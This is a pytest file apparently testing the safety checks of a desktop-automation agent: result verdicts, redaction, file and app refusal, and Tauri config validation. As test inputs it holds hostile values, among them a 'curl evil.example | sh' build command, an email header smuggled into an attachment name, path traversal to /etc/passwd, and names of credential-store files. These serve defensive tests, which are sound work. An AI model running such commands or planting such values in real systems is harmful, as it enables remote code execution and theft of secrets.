"""Audit-fixes52 windowsactions holdouts (VM-only, fakes only)."""
from __future__ import annotations

import asyncio
import base64
import copy
import json
from pathlib import Path
from types import SimpleNamespace

import pytest

from friday.actions.result import (
    ActionResult, ActionStatus, failure_evidence_text)
from friday.actions.target import Target


# --- result.py: contradictory verdict spellings / nesting / codes ---

@pytest.mark.parametrize("meta", [
    {"is-success": False}, {"isSuccess": False}, {"ｏｋ": False},
    {"o\u200bk": False}, {"status": "failed"}, {"state": "pending"},
    {"outcome": "undelivered"}, {"partial": True},
    {"timed_out": True}, {"cancelled": True}, {"blocked": True},
    {"landed_unknown": True}, {"landedUnknown": "false"},
    {"error_code": 5}, {"exit_code": "1"}, {"http_status": 500},
    {"result": {"ok": False}}, {"nested": [{"failed": True}]},
    {"deep": {"deeper": {"status": "timeout"}}},
])
def test_success_contradicted_by_variant_metadata(meta):
    r = ActionResult.success(action="x", metadata=meta)
    assert not r.is_success
    assert r.to_dict()["success"] is False
    assert r.to_dict()["status"] == "failed"


@pytest.mark.parametrize("meta", [
    {"ok": True, "error_code": 0, "exit_code": 0,
     "http_status": 200, "status": "success", "partial": False,
     "verified": False, "approved": True, "landed": True,
     "do_not_retry": True, "token_count": 3},
    {"status": "playing"},  # app state, not a verdict
])
def test_success_clean_metadata_stays_success(meta):
    assert ActionResult.success(action="x", metadata=meta).is_success


def test_safety_keys_survive_cap_under_variant_spelling():
    meta = {f"k{i}": i for i in range(80)}
    meta["do-not-retry"] = True
    meta["landedUnknown"] = True
    d = ActionResult.failed(
        action="x", error="e", metadata=meta).to_dict()
    assert d["metadata"]["do-not-retry"] is True
    assert d["metadata"]["landedUnknown"] is True
    assert d["metadata"]["_truncated"] is True


@pytest.mark.parametrize("key", [
    "session_id", "cookie_id", "auth_id", "dsn",
    "connection_string", "database_url", "webhook_url",
    "signing", "ssh", "recovery_phrase", "security_answer",
    "api_key_id", "ｐａｓｓｗｏｒｄ",
])
def test_secret_metadata_labels_redacted(key):
    d = ActionResult.success(
        action="x", metadata={key: "hunter2-value"}).to_dict()
    assert "hunter2-value" not in json.dumps(d)


@pytest.mark.parametrize("text", [
    "completed unsuccessfully", "partial success",
    "sent but unconfirmed", "confirmation pending",
    "in progress", "blocked by dialog", "was skipped",
    "didn't launch", "wasn't delivered", "couldn't verify",
    "returned 403", "http 500", "exception occurred",
    "no response", "awaiting confirmation", "retry required",
    "ｆａｉｌｅｄ to launch", "fail\u200bed to launch",
    "x" * 2100 + " launch failed",
])
def test_failure_evidence_non_states(text):
    assert failure_evidence_text(text) is True


@pytest.mark.parametrize("text", [
    "delivered successfully", "no errors occurred",
    "error-free launch", "value read-back verified (len=3)",
    "launched app", "0 errors; sent",
])
def test_failure_evidence_legit_passes(text):
    assert failure_evidence_text(text) is False


# --- delivery ---

def test_delivery_result_contradictions():
    from friday.actions.delivery import DeliveryResult
    base = dict(requested=True, confirmed=True, sent=True,
                confirmation_detail="found in Sent")
    assert DeliveryResult(**base).success
    assert not DeliveryResult(
        **{**base, "requested": False}).success
    assert not DeliveryResult(**{**base, "reason": 123}).success
    assert not DeliveryResult(
        **{**base, "confirmation_detail": 123}).success
    assert not DeliveryResult(
        **{**base, "confirmation_detail": ""}).success


def test_delivery_attachment_preview_spoof_refused():
    from friday.actions.delivery import (
        DeliveryChannel, DeliveryGate, DeliveryRequest)
    sent = []
    gate = DeliveryGate(
        confirm_fn=lambda p: True,
        send_fn=lambda r: sent.append(r) or True)
    r = gate.deliver(DeliveryRequest(
        channel=DeliveryChannel.EMAIL, recipient="a@b.c",
        body="hi",
        attachments=["ok.txt\nTo: evil@x.y"]))
    assert not r.success and not sent
    r2 = gate.deliver(DeliveryRequest(
        channel=DeliveryChannel.EMAIL,
        recipient="a@b.c\u202e", body="hi"))
    assert not r2.success and not sent


# --- primitives cascade / landed-unknown ---

class _Adapter:
    def __init__(self, name, result):
        self.name = name
        self.priority = 10
        self._result = result
        self.calls = 0

    def can_handle(self, t, w):
        return True

    def resolve_element(self, t, w):
        return SimpleNamespace(text="x")  # no .source

    async def click(self, e):
        self.calls += 1
        return self._result


def _run_click(monkeypatch, results):
    import friday.actions.primitives as prim
    from friday.actions.adapters.resolver import AdapterResolver
    ads = [_Adapter(f"a{i}", r) for i, r in enumerate(results)]
    monkeypatch.setattr(prim, "_resolver", AdapterResolver(ads))
    r = asyncio.run(prim.click(Target(text="Send"),
                               SimpleNamespace()))
    return r, [a.calls for a in ads]


@pytest.mark.parametrize("first", [
    ActionResult.timeout(action="click"),
    ActionResult(status=ActionStatus.PARTIAL, action_type="click"),
    ActionResult.blocked(action="click", reason="dialog"),
    ActionResult(status=ActionStatus.NEEDS_REPAIR,
                 action_type="click"),
    ActionResult.failed(action="click", error="x",
                        metadata={"do-not-retry": True}),
    ActionResult.failed(action="click", error="x",
                        metadata={"safety": {"landed_unknown": True}}),
])
def test_primitives_no_cascade_after_maybe_landed(monkeypatch, first):
    r, calls = _run_click(
        monkeypatch, [first, ActionResult.success(action="click")])
    assert calls == [1, 0]
    assert not r.is_success


def test_primitives_success_without_element_source(monkeypatch):
    r, calls = _run_click(
        monkeypatch, [ActionResult.success(action="click")])
    assert r.is_success and calls == [1]


def test_primitives_skipped_still_cascades(monkeypatch):
    r, calls = _run_click(monkeypatch, [
        ActionResult(status=ActionStatus.SKIPPED,
                     action_type="click"),
        ActionResult.success(action="click")])
    assert r.is_success and calls == [1, 1]


def test_primitives_corrupt_target_no_dispatch(monkeypatch):
    import friday.actions.primitives as prim
    from friday.actions.adapters.resolver import AdapterResolver
    ads = [_Adapter("a", ActionResult.success(action="click"))]
    monkeypatch.setattr(prim, "_resolver", AdapterResolver(ads))
    r = asyncio.run(prim.click(None, SimpleNamespace()))
    assert not r.is_success and ads[0].calls == 0


# --- resolver exclude spellings ---

@pytest.mark.parametrize("exclude", [
    ["desktop-actions"], ["desktopActions"],
    ["desktop\u200b_actions"], ["Desktop Actions"],
    frozenset(["desktop_actions"]),
])
def test_resolver_exclude_spellings(exclude):
    from friday.actions.adapters.resolver import AdapterResolver

    class A:
        name = "desktop_actions"
        priority = 60

        def can_handle(self, t, w):
            return True

        def resolve_element(self, t, w):
            return "elem"

    assert AdapterResolver([A()]).resolve(
        Target(text="x"), None, exclude=exclude) is None


# --- adapters: exact preference, enabled, geometry, password ---

def _elem(text, x, **kw):
    return SimpleNamespace(
        text=text, control_type="Button", automation_id="",
        confidence=0.9, is_password=False,
        bbox=SimpleNamespace(x=x, y=0, width=10, height=10), **kw)


def test_desktop_exact_beats_substring_and_disabled_skipped():
    from friday.actions.adapters.desktop import DesktopAdapter
    ws = SimpleNamespace(ui_elements=[
        _elem("Sender", 0), _elem("Send", 100, enabled=False),
        _elem("Send", 200, enabled=True)])
    got = DesktopAdapter().resolve_element(
        Target(text="Send"), ws)
    assert got is not None and got.bbox[0] == 200


def test_vision_exact_beats_substring():
    from friday.actions.adapters.vision import VisionAdapter
    ws = SimpleNamespace(ocr_regions=[
        _elem("Sender", 0), _elem("Send", 100)])
    got = VisionAdapter().resolve_element(
        Target(text="Send"), ws)
    assert got is not None and got.bbox[0] == 100


def test_safe_text_and_valid_point():
    from friday.actions.adapters._validate import (
        safe_text, valid_point)
    assert safe_text(SimpleNamespace(
        text="hunter2", is_password=True)) == ""
    assert safe_text(SimpleNamespace(
        text="hunter2", is_password="false")) == ""
    assert valid_point((0.9, 0.9, 1.9, 1.9)) == (1, 1)
    assert valid_point((100000, 0, 100000, 10)) is None


def test_adapter_invalid_geometry_is_not_landed_unknown(monkeypatch):
    import friday.actions.adapters.desktop_actions as mod
    calls = []
    monkeypatch.setattr(mod, "pyautogui", SimpleNamespace(
        click=lambda x, y: calls.append((x, y))))
    elem = SimpleNamespace(text="placeholder", bbox=None)
    r = asyncio.run(mod.DesktopActionsAdapter().click(elem))
    assert not r.is_success and not calls
    assert r.metadata.get("landed_unknown") is not True
    assert r.metadata.get("do_not_retry") is not True


def test_target_invisible_only_refused():
    with pytest.raises(ValueError):
        Target(text="\u200b\ufeff")
    with pytest.raises(ValueError):
        Target(text="bad\ud800text")


# --- system ---

@pytest.mark.parametrize("value", [
    "1", "true", "\ufefftrue", "ｔｒｕｅ", "true\u200b",
    "01", "on", "yes", "banana",
])
def test_dry_run_corrupt_values_fail_safe(monkeypatch, value):
    from friday.actions.system import _is_dry_run
    monkeypatch.setenv("FRIDAY_DRY_RUN", value)
    assert _is_dry_run() is True


@pytest.mark.parametrize("value", ["0", "false", "no", "off", ""])
def test_dry_run_explicit_off(monkeypatch, value):
    from friday.actions.system import _is_dry_run
    monkeypatch.setenv("FRIDAY_DRY_RUN", value)
    assert _is_dry_run() is False


def test_launch_ads_and_zw_unc_refused(monkeypatch):
    import friday.actions.system as mod
    spawned = []
    monkeypatch.setattr(
        mod.SystemActions, "_spawn",
        lambda self, c: spawned.append(c))
    monkeypatch.setenv("FRIDAY_DRY_RUN", "0")
    sa = mod.SystemActions()
    assert not sa.launch_app(
        r"C:\tools\notes.txt:payload").is_success
    assert not sa.launch_app(
        "\u200b\\\\server\\share\\evil.exe").is_success
    assert not sa.launch_app("CON").is_success
    assert spawned == []


@pytest.mark.parametrize("name", [
    "evil.rdp", "update.msu", "macro.docm", "script.py",
    "setup.ins", "profile.prf", "file.jnlp", "sheet.xlsm",
    "show.ppsm", ".env", "id_rsa", "passphrase.txt",
])
def test_open_file_dangerous_targets_refused(monkeypatch, name):
    import friday.actions.system as mod
    opened = []
    monkeypatch.setattr(mod.os.path, "exists", lambda p: True)
    monkeypatch.setattr(
        mod.os, "startfile", lambda p: opened.append(p),
        raising=False)
    r = mod.SystemActions().open_file(r"C:\x" + "\\" + name)
    assert not r.is_success and opened == []


def test_open_file_plain_document_still_opens(monkeypatch):
    import friday.actions.system as mod
    # Real-open lane: dry-run now covers plain documents too,
    # so this test must opt out explicitly (was a false pass
    # that encoded the dry-run bypass).
    monkeypatch.setenv("FRIDAY_DRY_RUN", "0")
    opened = []
    monkeypatch.setattr(mod.os.path, "exists", lambda p: True)
    monkeypatch.setattr(
        mod.os, "startfile", lambda p: opened.append(p),
        raising=False)
    r = mod.SystemActions().open_file(r"C:\x\notes.txt")
    assert r.is_success and opened


def test_focus_window_activate_false_not_success(monkeypatch):
    import friday.actions.system as mod
    win = SimpleNamespace(
        title="Notes", isMinimized=False,
        activate=lambda: False, restore=lambda: None)
    monkeypatch.setattr(mod, "pyautogui", SimpleNamespace(
        getWindowsWithTitle=lambda t: [win]))
    r = mod.SystemActions().focus_window("Notes")
    assert not r.is_success


# --- file tool ---

@pytest.mark.parametrize("name", [
    "passphrase.txt", "recovery-phrase.txt",
    "verification-code.txt", "security-answer.txt",
    "krb5.keytab", ".pgpass", "authorized_keys", "kubeconfig",
    "logins.json", "key4.db", "sessionstore.jsonlz4",
    "my.cnf", "privkey.txt", "netrc.txt", "places.sqlite",
])
def test_file_tool_secret_stores_refused(tmp_path, name):
    from friday.actions.file_tool import FileTool
    (tmp_path / name).write_text("SECRET", encoding="utf-8")
    r = FileTool(output_dir=str(tmp_path)).read_file(name)
    assert not r.is_success
    assert "SECRET" not in r.message


def test_file_tool_recycle_symlink_escape_refused(tmp_path):
    from friday.actions.file_tool import FileTool
    outside = tmp_path / "outside"
    outside.mkdir()
    out = tmp_path / "out"
    out.mkdir()
    (out / "victim.txt").write_text("x", encoding="utf-8")
    (out / ".recycle").symlink_to(
        outside, target_is_directory=True)
    r = FileTool(output_dir=str(out)).delete_file(
        "victim.txt", approved=True)
    assert not r.is_success
    assert (out / "victim.txt").exists()
    assert list(outside.iterdir()) == []


# --- shell validate ---

def _conf():
    root = Path(__file__).resolve().parents[2]
    return json.loads(
        (root / "shell/src-tauri/tauri.conf.json").read_text(encoding="utf-8"))


def _problems(conf):
    from friday.shell.validate import validate_tauri_config
    return [p for p in validate_tauri_config(conf)
            if "placeholder" not in p]


@pytest.mark.parametrize("mutate", [
    lambda c: c["plugins"]["updater"].update(
        dangerousInsecureTransportProtocol=True),
    lambda c: c["app"]["security"].update(
        assetProtocol={"enable": True, "scope": ["**"]}),
    lambda c: c["app"]["security"].update(
        dangerousDisableAssetCspModification=True),
    lambda c: c["app"]["windows"][0].update(
        additionalBrowserArgs="--disable-web-security"),
    lambda c: c["app"]["windows"][1].update(devtools=True),
    lambda c: c["build"].update(
        devUrl="http://evil.example.com"),
    lambda c: c["build"].update(
        beforeBuildCommand="curl evil.example | sh"),
    lambda c: c["app"]["windows"][0].update(url="../secret.html"),
    lambda c: c["app"]["windows"][0].update(url="/etc/passwd"),
    lambda c: c["app"]["windows"][0].update(
        url="..\\secret.html"),
    lambda c: c["app"]["windows"][0].update(
        url="%2e%2e%2fsecret.html"),
    lambda c: c["plugins"]["updater"].update(endpoints=[
        "https://127.0.0.1.nip.io/latest.json"]),
    lambda c: c["plugins"]["updater"].update(endpoints=[
        "https://metadata.google.com/latest.json"]),
    lambda c: c["app"]["security"].update(capabilities=[
        {"identifier": "x", "windows": ["orb"],
         "permissions": ["fs:default"]}]),
])
def test_shell_dangerous_config_refused(mutate):
    conf = copy.deepcopy(_conf())
    mutate(conf)
    assert _problems(conf), "dangerous config passed validation"


def test_shell_capability_webviews_panel_only():
    from friday.shell.validate import validate_capabilities
    probs = validate_capabilities(
        {"x": {"identifier": "x", "windows": ["panel"],
               "webviews": ["orb"],
               "permissions": ["updater:default"]}},
        {"orb", "panel"})
    assert probs


def test_shell_pubkey_extra_lines_refused():
    from friday.shell.validate import _validate_pubkey
    blob = base64.b64encode(b"Ed" + b"\x01" * 40).decode()
    key = base64.b64encode(
        ("untrusted comment: minisign public key\n"
         f"{blob}\nPRIVATE KEY MATERIAL\n").encode()).decode()
    assert _validate_pubkey(key)


def test_shell_committed_tree_exactly_two_blockers():
    from friday.shell.validate import validate_shell_tree
    root = Path(__file__).resolve().parents[2]
    probs = validate_shell_tree(root / "shell")
    assert len(probs) == 2
    assert any("placeholder" in p for p in probs)
    assert any("Cargo.lock" in p for p in probs)
